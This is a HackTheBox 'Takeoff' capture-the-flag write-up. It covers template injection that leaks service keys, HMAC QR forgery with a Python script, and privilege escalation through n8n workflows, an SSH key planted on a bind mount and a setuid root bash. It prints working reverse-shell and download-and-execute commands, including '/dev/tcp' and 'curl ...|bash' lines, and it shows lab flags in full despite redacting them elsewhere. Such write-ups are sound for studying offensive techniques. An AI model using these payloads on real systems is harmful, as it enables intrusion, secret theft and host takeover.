---
title: HackTheBox — Takeoff
author: NeoVirex
categories: [CTF,HTB]
tags: [CTF, HTB]
date: 2026-11-06
render_with_liquid: false
media_subpath: /images/hackthebox/hackthebox_Takeoff
image:
  path: room.png

description: "There are four distinct trust failures: user notes are evaluated as a template; that leaks the ticket HMAC key; the leaked key permits QR forgery against an unauthenticated check-in API; and root in the n8n container can alter files on a host bind mount. `www-data`, container root, and host root are separate privilege levels."
---
This documents the instance solved on **2026-11-06**. The supplied walkthrough had stale identifiers and flags. On this instance the flags were:

```text
user.txt : 7f888638[REDACTED]65a897a3
root.txt : a294a[REDACTED]db89a9f9520
```

The target resolved to `10.129.11.44`; the attacker VPN address was `10.10.17.82`. HTB addresses, schedules, PNRs, tickets, API keys, and flags can change between resets and users. Refresh them; do not blindly reuse sample values.

## 1. The chain at a glance

```text
Ticket notes
   │  SSTI while generating PDF
   ▼
/proc/self/environ reveals ticket HMAC key + n8n API key
   │
   ├── Forge signed ticket QR ── POST /api/check-in ── command execution as www-data
   │
   └── n8n API (loopback, root container) ── Execute Command node
                                          │
                                          ▼
                            /home/kpark mounted at container /root
                                          │
                     host-root-owned setuid Bash on the host mount
                                          ▼
                                  kpark → euid 0 → root flag
```

There are four distinct trust failures: user notes are evaluated as a template; that leaks the ticket HMAC key; the leaked key permits QR forgery against an unauthenticated check-in API; and root in the n8n container can alter files on a host bind mount. `www-data`, container root, and host root are separate privilege levels.

## 2. Scope, setup, and current evidence

Use this only against the active HTB Takeoff lab. At solve time, saved recon showed SSH/22 and HTTP/80. A targeted check is sufficient to refresh those clues:

```bash
export TARGET=takeoff.htb
export ATTACKER=10.10.17.82   # refresh: ip -4 -o addr show dev tun0
getent hosts "$TARGET"
ip -4 -o addr show dev tun0
nmap -Pn -sC -sV -p22,80 -oN takeoff-ports.txt "$TARGET"
curl -sS -D - "http://$TARGET/" -o /dev/null | sed -n '1,20p'
```

Expected web clues include nginx and `X-Powered-By: Echo`, pointing to a Go Echo application. Do not repeat broad scans if the instance has already been enumerated.

The workspace helper created during the solve is [takeoff.sh](/home/neo/pro/takeoff/takeoff.sh). It refreshes schedules/seats, keeps output under a run directory, and asks for typed confirmation before booking/payment/check-in POSTs. Run it from the machine folder:

```bash
> cd /home/neo/pro/ctf/htb/machines/takeoff
> cat /home/neo/pro/takeoff/takeoff.sh
```
```
## https://Neo-virex.github.io/images/hackthebox/hackthebox_Takeoff/script.sh

> bash /home/neo/pro/takeoff/takeoff.sh --help
```

## 3. Session and booking

### 3.1 Check the existing cookie

The saved cookie belonged to user ID 3, while old `payload.txt` described user ID 2. The helper reports the mismatch and does not rewrite `cookies.txt`:

```bash
bash /home/neo/pro/takeoff/takeoff.sh preflight
```

The preflight decodes JWT header/payload but does **not** verify the HS256 signature. Changing `user_id` or `exp` and reusing the old signature will not produce a valid cookie. The JWT secret was not needed for the exploit. `alg=none`, `kid`, and `jku` were dead ends in prior testing.

If you need a fresh account, use your own lab credentials and protect the cookie jar:

```bash
umask 077
curl -sS -i -c cookies.txt -X POST "http://$TARGET/sign-up" \
  -d 'name=CTF User&email=ctf-user@example.htb&password=UseYourOwnLabPassword123&terms=on'
curl -sS -i -c cookies.txt -b cookies.txt -X POST "http://$TARGET/sign-in" \
  --data-urlencode 'email=ctf-user@example.htb' \
  --data-urlencode 'password=UseYourOwnLabPassword123'
```

The account and password are placeholders. Successful registration/login redirects to sign-in/dashboard. Skip this if a current session works.

### 3.2 Refresh schedules and seats

Do not reuse old sample schedule `5460` or seat `81`. Current search for HTB → ATR on 2026-11-07 returned schedule `5183`; its seat map showed seat ID `181` as First-class `1A`.

```bash
bash /home/neo/pro/takeoff/takeoff.sh discover
bash /home/neo/pro/takeoff/takeoff.sh seatmap 5183
```

Observed output:

```text
Schedule IDs: 5183
Search: HTB -> ATR on 2026-11-07 (pax=1, class=Any)
181 -> 1A
182 -> 1B
183 -> 1C
```

If no schedules appear, change the route/date instead of guessing:

```bash
ORIGIN=HTB DESTINATION=GLW FLIGHT_DATE=2026-11-07 \
  bash /home/neo/pro/takeoff/takeoff.sh discover
```

### 3.3 Create and pay for a booking

The helper creates the booking, adds the supplied test payment card, and reads the payment-card choice from the booking’s payment form. It asks for `BOOK` and `PAY` before changing challenge state. On this run it created PNR `QJQ8FT`, card ID `4`:

```bash
bash /home/neo/pro/takeoff/takeoff.sh book 5183 181
```

For the already-created booking, payment was resumed without creating another booking:

```bash
bash /home/neo/pro/takeoff/takeoff.sh pay QJQ8FT 4
```

After payment, retrieve the check-in QR:

```bash
bash /home/neo/pro/takeoff/takeoff.sh checkin
```

The helper writes the current QR, decoded bytes, headers, and responses under `/home/neo/pro/takeoff/output/takeoff-run-*`; its pointer file is `/home/neo/pro/takeoff/.takeoff-last-run`. It does not modify the cookie. If multiple cards are present, review the payment form and set `PAYMENT_CARD_ID` explicitly rather than assuming an ID. Keep terminal commands in the machine directory for input files, but store generated scripts and output in `/home/neo/pro/takeoff`.

The QR on this run was 284 bytes: 252 bytes gob plus a 32-byte HMAC-SHA256. Its decoded JSON was:

```json
{
  "PNR": "QJQ8FT",
  "Token": "0977d2f1cbd312cb54902d5703f9a47e",
  "Seat": "1A",
  "Passenger": "CTF Test User",
  "NotifyCmd": "check-in-notify --pnr QJQ8FT --email neo@test.htb"
}
```

The authenticated `/check-in` page showed no trip before the booking. The API `/api/check-in` accepted the forged QR without an authentication cookie.

## 4. SSTI in ticket notes leaks service secrets

### 4.1 Put a template in your own ticket notes

The normal HTML view escaped the notes, but the PDF generator evaluated them as a Go template. Its custom `.File` method could read `/proc/self/environ`:

```bash
umask 077
mkdir -p /home/neo/pro/takeoff/output
PNR=QJQ8FT
curl -sS -b cookies.txt -X POST "http://$TARGET/tickets/$PNR/notes" \
  --data-urlencode 'notes={{ .File "/proc/self/environ" }}' \
  -o /home/neo/pro/takeoff/output/notes-response.html
curl -sS -b cookies.txt "http://$TARGET/tickets/$PNR/download" \
  -o /home/neo/pro/takeoff/output/ticket.pdf
file /home/neo/pro/takeoff/output/ticket.pdf
pdftotext -raw /home/neo/pro/takeoff/output/ticket.pdf /home/neo/pro/takeoff/output/ticket.txt
```

Expected: `file` identifies a PDF. Text around the Notes section includes `USER=www-data`, `TICKET_VALIDATION_TOKEN`, and `N8N_API_KEY`. The HTML notes remaining escaped is not contradictory: the ordinary page and PDF path render the value differently.

### 4.2 Recover wrapped secrets safely

PDF extraction wrapped long environment strings and split the ticket-key variable name/value across lines. Joining whitespace from Notes recovered the 64-character ticket key. Store secrets privately and do not print them into shared logs:

```bash
umask 077
mkdir -p /home/neo/pro/takeoff/output/loot
python3 - <<'PY'
import re
from pathlib import Path
text = Path('/home/neo/pro/takeoff/output/ticket.txt').read_text(errors='replace')
notes = text.split('Notes', 1)[1].split('Scan QR', 1)[0]
flat = re.sub(r'\s+', '', notes)
ticket = re.search(r'TICKET_VALIDATION_TOKEN=([A-Za-z0-9]{64})', flat)
n8n = re.search(r'N8N_API_KEY=(eyJ[A-Za-z0-9._-]+)', flat)
if not ticket or not n8n:
    raise SystemExit('Could not recover expected environment variables; inspect text/wrapping')
loot = Path('/home/neo/pro/takeoff/output/loot')
loot.mkdir(parents=True, exist_ok=True)
loot.chmod(0o700)
(loot / 'ticket-validation-token').write_text(ticket.group(1) + '\n')
(loot / 'n8n-api-key').write_text(n8n.group(1) + '\n')
print('Recovered ticket and n8n keys into the private project output folder; values were not printed.')
PY
chmod 600 /home/neo/pro/takeoff/output/loot/ticket-validation-token /home/neo/pro/takeoff/output/loot/n8n-api-key
```

The JWT secret was irrelevant to the final path. The ticket HMAC key authenticates the QR, and the n8n API key enables the later container workflow path.

## 5. Forge the check-in QR

### 5.1 Verify the original HMAC first

For raw QR bytes `raw`, the final 32 bytes are the MAC; the preceding bytes are gob. HMAC signs the gob bytes, not the base64 representation:

```bash
python3 - <<'PY'
import hashlib, hmac
from pathlib import Path
run = Path(Path('/home/neo/pro/takeoff/.takeoff-last-run').read_text().strip())
raw = run.joinpath('qr.bin').read_bytes()
key = Path('/home/neo/pro/takeoff/output/loot/ticket-validation-token').read_bytes().strip()
gob, sig = raw[:-32], raw[-32:]
valid = hmac.compare_digest(hmac.new(key, gob, hashlib.sha256).digest(), sig)
print('valid:', valid, 'gob bytes:', len(gob), 'signature bytes:', len(sig))
if not valid: raise SystemExit('Wrong key, wrong ticket, or malformed QR')
PY
```

Expected for this ticket: `valid: True gob bytes: 252 signature bytes: 32`.

### 5.2 Fast method used: length-preserving edit

The gob value contains JSON as its single `Data []byte` field. In this QR the JSON began at byte offset 88. Instead of installing Go, I changed only `NotifyCmd`, padded the replacement with spaces to preserve its byte length, replaced the same byte range, and recomputed HMAC-SHA256. Keeping the data length unchanged preserves the gob framing around the byte slice.

This requires a valid QR and matching key from the same instance. Preserve JSON property order and compact separators; verify the new JSON byte length exactly matches the old one. The original command field here was 49 bytes. `curl -s http://10.10.17.82:8000/c|bash` fit and was padded with trailing spaces, which a shell ignores.

Create the command served back to the target:

```bash
umask 077
mkdir -p /home/neo/pro/takeoff/output/callback /home/neo/pro/takeoff/output/loot
cat > /home/neo/pro/takeoff/output/callback/c <<'EOF'
bash -i >& /dev/tcp/10.10.17.82/4444 0>&1
EOF
chmod 600 /home/neo/pro/takeoff/output/callback/c
```

Create `/home/neo/pro/takeoff/output/loot/forge_qr.py`:

```python
#!/usr/bin/env python3
import base64, hashlib, hmac, json, pathlib, sys
if len(sys.argv) < 2: raise SystemExit('usage: forge_qr.py COMMAND [ARGS...]')
run = pathlib.Path(pathlib.Path('/home/neo/pro/takeoff/.takeoff-last-run').read_text().strip())
raw = run.joinpath('qr.bin').read_bytes()
key = pathlib.Path('/home/neo/pro/takeoff/output/loot/ticket-validation-token').read_bytes().strip()
gob, sig = raw[:-32], raw[-32:]
if not hmac.compare_digest(hmac.new(key, gob, hashlib.sha256).digest(), sig):
    raise SystemExit('original QR HMAC is invalid')
start = gob.find(b'{"PNR"')
end = gob.find(b'}', start) + 1
if start < 0 or end <= start: raise SystemExit('ticket JSON not found')
obj = json.loads(gob[start:end])
command = ' '.join(sys.argv[1:])
old_len = len(obj['NotifyCmd'].encode())
if len(command.encode()) > old_len:
    raise SystemExit(f'command too long: {len(command)} > {old_len} bytes')
obj['NotifyCmd'] = command + ' ' * (old_len - len(command.encode()))
new_json = json.dumps(obj, separators=(',', ':')).encode()
if len(new_json) != end - start:
    raise SystemExit('JSON byte length changed; refusing malformed gob')
new_gob = gob[:start] + new_json + gob[end:]
new_sig = hmac.new(key, new_gob, hashlib.sha256).digest()
forged = new_gob + new_sig
run.joinpath('forged-qr.bin').write_bytes(forged)
run.joinpath('forged-qr-data.txt').write_text(base64.b64encode(forged).decode())
print('forged QR bytes:', len(forged), 'NotifyCmd:', obj['NotifyCmd'].rstrip())
```

Generate the forged payload and run two listeners in separate terminals:

```bash
python3 /home/neo/pro/takeoff/output/loot/forge_qr.py 'curl -s http://10.10.17.82:8000/c|bash'
python3 -m http.server 8000 --bind 10.10.17.82 --directory /home/neo/pro/takeoff/output/callback
```

```bash
nc -lvnp 4444
```

Submit the forged QR. No session cookie is required for this API endpoint:

```bash
RUN="$(cat /home/neo/pro/takeoff/.takeoff-last-run)"
curl -sS --max-time 20 -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "qr_data@$RUN/forged-qr-data.txt" --data 'gate=WEB' \
  "http://$TARGET/api/check-in"
```

The HTTP server should log a GET from the target, and netcat should receive a shell. On this run the callback came from `10.129.11.44`; the prompt was:

```text
www-data@takeoff:/opt/htb-airways/booking$
```

Verify the foothold:

```sh
id
hostname
pwd
```

Expected:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
takeoff.htb
/opt/htb-airways/booking
```

HMAC is doing its job: any QR byte change invalidates the old signature. The exploit works because the signing key leaked, allowing a new valid MAC. JWT `alg=none` has no bearing on this ticket format.

### 5.3 More general method: encode gob with Go

For arbitrary JSON lengths, use Go's `encoding/gob` to encode the registered interface type and then calculate HMAC. `go` was unavailable in the solve environment, so the length-preserving method above was used. This encoder illustrates the general approach:

```bash
mkdir -p /tmp/gobtest/gob /tmp/gobtest/enc
cat >/tmp/gobtest/gob/gob.go <<'EOF'
package gob
type VerifyTicketAuthenticity struct { Data []byte }
EOF

cat >/tmp/gobtest/enc/main.go <<'EOF'
package main
import (
  "bytes"
  "encoding/gob"
  "fmt"
  "os"
  mgob "gobtest/gob"
)
func main() {
  gob.Register(&mgob.VerifyTicketAuthenticity{})
  var value any = &mgob.VerifyTicketAuthenticity{Data: []byte(os.Args[1])}
  var out bytes.Buffer
  if err := gob.NewEncoder(&out).Encode(&value); err != nil { panic(err) }
  fmt.Printf("%x", out.Bytes())
}
EOF

cd /tmp/gobtest
go mod init gobtest
go build -o enc/enc ./enc
```

Register the same interface type name (`*gob.VerifyTicketAuthenticity`) as the application. Before using generated data, encode an unchanged ticket and compare it with the original gob; a type-name or interface-encoding mismatch yields a signed but undecodable QR.

## 6. From `www-data` to the n8n container

### 6.1 Confirm the local service and process

The web shell could reach n8n on loopback even though n8n was not exposed as a remote port:

```sh
curl -sS http://127.0.0.1:5678/healthz
ps -eo user,pid,args | grep -E 'n8n|htb-air' | grep -v grep
```

Expected health response:

```json
{"status":"ok"}
```

The web service ran as `www-data`; n8n ran as root in its container. Read the n8n key from the web process environment:

```sh
PID=1769  # refresh this on your instance; this PID was instance-specific
KEY=$(tr '\0' '\n' < "/proc/$PID/environ" | sed -n 's/^N8N_API_KEY=//p')
test -n "$KEY" && echo 'n8n key found'
curl -sS -H "X-N8N-API-KEY: $KEY" http://127.0.0.1:5678/api/v1/workflows
```

Avoid printing the key. On this instance the workflow list included `Check-In Notify` and `Schedule Change Alerter`.

### 6.2 Create a workflow to read the user flag

The workflow uses a Webhook node connected to an Execute Command node. The connection target is the **node name** `Execute Command`, not its ID `cmd`; using the ID returned HTTP 400 during the solve.

```sh
cat >/tmp/wf-user.json <<'JSON'
{"name":"Takeoff User Flag Read","nodes":[{"parameters":{"path":"takeoff-user-check","options":{},"responseMode":"lastNode"},"id":"wh","name":"Webhook","type":"n8n-nodes-base.webhook","typeVersion":2,"position":[0,0],"webhookId":"takeoff-user-check"},{"parameters":{"command":"id; hostname; grep ' /root ' /proc/mounts; cat /root/user.txt; true"},"id":"cmd","name":"Execute Command","type":"n8n-nodes-base.executeCommand","typeVersion":1,"position":[220,0]}],"connections":{"Webhook":{"main":[[{"node":"Execute Command","type":"main","index":0}]]}},"settings":{}}
JSON

curl -sS -H "X-N8N-API-KEY: $KEY" -H 'Content-Type: application/json' \
  --data-binary @/tmp/wf-user.json http://127.0.0.1:5678/api/v1/workflows
```

Copy the returned workflow ID, activate it, and call its webhook:

```sh
WFID=<id-returned-above>
curl -sS -X POST -H "X-N8N-API-KEY: $KEY" \
  "http://127.0.0.1:5678/api/v1/workflows/$WFID/activate"
curl -sS http://127.0.0.1:5678/webhook/takeoff-user-check
```

The current instance returned `uid=0(root)` in the container and the user flag:

```text
7f88863895d538a26c20ffdd65a897a3
```

The workflow output also showed `/dev/sda4` mounted at `/root`. This is the bridge to the host escalation.

## 7. Container root to host root

### 7.1 Why container root alone was not enough

The n8n Execute Command node ran as UID 0 inside the container, but `/root` in that container was a bind mount of host `/home/kpark`. It exposed `user.txt`; it did not expose host `/root/root.txt`. The web account had no Docker socket. The intended route was to use container root's write access to create a host-root-owned setuid file in the mounted home, then execute it as `kpark`.

On this instance, mount output showed:

```text
/dev/sda4 /root ext4 rw,relatime,errors=remount-ro 0 0
```

There was no `nosuid` option. The host SSH account `kpark` had UID/GID 1001.

### 7.2 Install a temporary SSH key

Generate a key pair locally, then use a temporary n8n workflow to put its public key into `/root/.ssh/authorized_keys` (the host path `/home/kpark/.ssh/authorized_keys`). Set ownership to 1001 and restrictive permissions:

```bash
ssh-keygen -t ed25519 -N '' -f /home/neo/pro/takeoff/output/loot/kpark_takeoff
cat /home/neo/pro/takeoff/output/loot/kpark_takeoff.pub
```

The workflow command, with the generated public key substituted:

```sh
mkdir -p /root/.ssh
printf '%s\n' 'ssh-ed25519 AAAA... your-comment' > /root/.ssh/authorized_keys
chown -R 1001:1001 /root/.ssh
chmod 700 /root/.ssh
chmod 600 /root/.ssh/authorized_keys
true
```

Trigger that workflow and test SSH:

```bash
ssh -i /home/neo/pro/takeoff/output/loot/kpark_takeoff -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null kpark@"$TARGET" 'id; hostname; cat ~/user.txt'
```

Expected: `uid=1001(kpark)`. The user flag should match the one read through the container mount.

### 7.3 Copy host Bash and set its SUID bit

Copy `/bin/bash` from the target host as `kpark`; this avoids depending on the container's Bash or libraries:

```bash
scp -i /home/neo/pro/takeoff/output/loot/kpark_takeoff -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null /bin/bash kpark@"$TARGET":/home/kpark/pwnbash
```

Use another n8n Execute Command workflow to change the owner and mode through the bind mount:

```sh
chown root:root /root/pwnbash
chmod 4755 /root/pwnbash
ls -ln /root/pwnbash
true
```

Expected:

```text
-rwsr-xr-x 1 0 0 ... /root/pwnbash
```

The owner execute position contains `s`, meaning setuid. The file is on the host's `/home/kpark` filesystem, so container root's ownership/mode change applies to the host file.

### 7.4 Execute with the effective UID preserved

```bash
ssh -i /home/neo/pro/takeoff/output/loot/kpark_takeoff -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null kpark@"$TARGET" \
  '/home/kpark/pwnbash -p -c "id; printf rootflag=; cat /root/root.txt"'
```

On the solved instance:

```text
uid=1001(kpark) gid=1001(kpark) euid=0(root) groups=1001(kpark)
rootflag=a294a2e89a5ea22d34789db89a9f9520
```

The `-p` matters: Bash may drop an inherited elevated effective UID in some contexts. Here it preserved `euid=0`, allowing the process to read the host root flag.

## 8. Faster paths and technical alternatives

### Fastest practical route

1. Reuse a valid session cookie if it is current.
2. Refresh schedules/seats with the helper instead of copying old IDs.
3. Use the PDF `.File` payload to leak both service keys.
4. Use the same-length gob edit to avoid installing Go.
5. Use a short downloader/pipeline command to fetch a longer shell script from the VPN listener.
6. Use minimal n8n workflows for the flag read and host-mount changes; delete them afterward.

This keeps dependencies low and makes each privilege transition observable.

### General gob method

Use Go `encoding/gob` and compute HMAC after encoding. This supports arbitrary JSON lengths, but requires Go and exact interface registration. Compare an unchanged re-encoding against the captured gob before trusting it.

### Non-interactive RCE proof

Instead of a reverse shell, make `NotifyCmd` issue a request to a private HTTP listener and observe the callback. That proves command execution without an interactive shell. It does not return command output unless the payload explicitly sends it back. Do not place flags or tokens in public callback URLs.

### Alternative host escalation checks

Check `sudo -n -l`, local SUID files, Docker socket access, and mount details from the foothold. On this instance, the useful path was the writable host-home bind mount; `www-data` had no Docker socket and no simpler sudo route. Avoid unrelated password guessing or SQLi once the evidence points to the ticket/PDF chain.

## 9. Dead ends and interpretation

- **JWT edits:** changing the payload without the JWT key invalidates HS256. The QR HMAC is a separate key and format.
- **`alg=none`, `kid`, `jku`, empty JWT:** rejected in earlier challenge tests and unnecessary here.
- **HTML notes look escaped:** HTML and PDF use separate render paths; validate the PDF.
- **Remote scan does not show 5678:** n8n is bound to `127.0.0.1`; test loopback from the foothold.
- **Editing QR invalidates it:** expected; use the leaked key to sign the modified gob.
- **Container UID 0 is not host root:** prove the mount and host `euid` separately.
- **n8n says unknown connection target:** `connections` references the node name `Execute Command`, not ID `cmd`.
- **Workflow output disappears on optional file errors:** append `true` or `|| true` so an expected missing file does not make the node fail.

## 10. Cleanup and final state

Remove the artifacts created for this solve:

```bash
ssh -i /home/neo/pro/takeoff/output/loot/kpark_takeoff -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null kpark@"$TARGET" \
  'rm -f /home/kpark/pwnbash /home/kpark/.ssh/authorized_keys; rmdir /home/kpark/.ssh 2>/dev/null || true'
```

From the `www-data` shell, delete temporary n8n workflows using the IDs returned at creation:

```sh
for id in <workflow-id-1> <workflow-id-2> <workflow-id-3>; do
  curl -sS -o /dev/null -w "$id %{http_code}\n" -X DELETE \
    -H "X-N8N-API-KEY: $KEY" "http://127.0.0.1:5678/api/v1/workflows/$id"
done
```

Stop local listeners and remove private keys/recovered service secrets. In this run, the SSH key, host setuid binary, three temporary workflows, callback server, and local exploit secrets were removed. The simulated booking `QJQ8FT` and test card ID `4` remain in the challenge account.

## 11. Verified result

The instance was solved through:

```text
SSTI in ticket PDF → service-secret leak → valid forged gob/HMAC QR
→ unauthenticated check-in command execution as www-data
→ n8n Execute Command as container root
→ host /home/kpark bind mount → SUID Bash → host euid 0
```

```text
user.txt : 7f888[REDACTED]a897a3
root.txt : a294a[REDACTED]9a9f9520
```

All identifiers and flags are instance-specific. After a reset, retrieve the values from the current machine instead of trusting this file.

<style>
.center img {display:block; margin:auto;}
.wrap pre{white-space: pre-wrap;}
</style>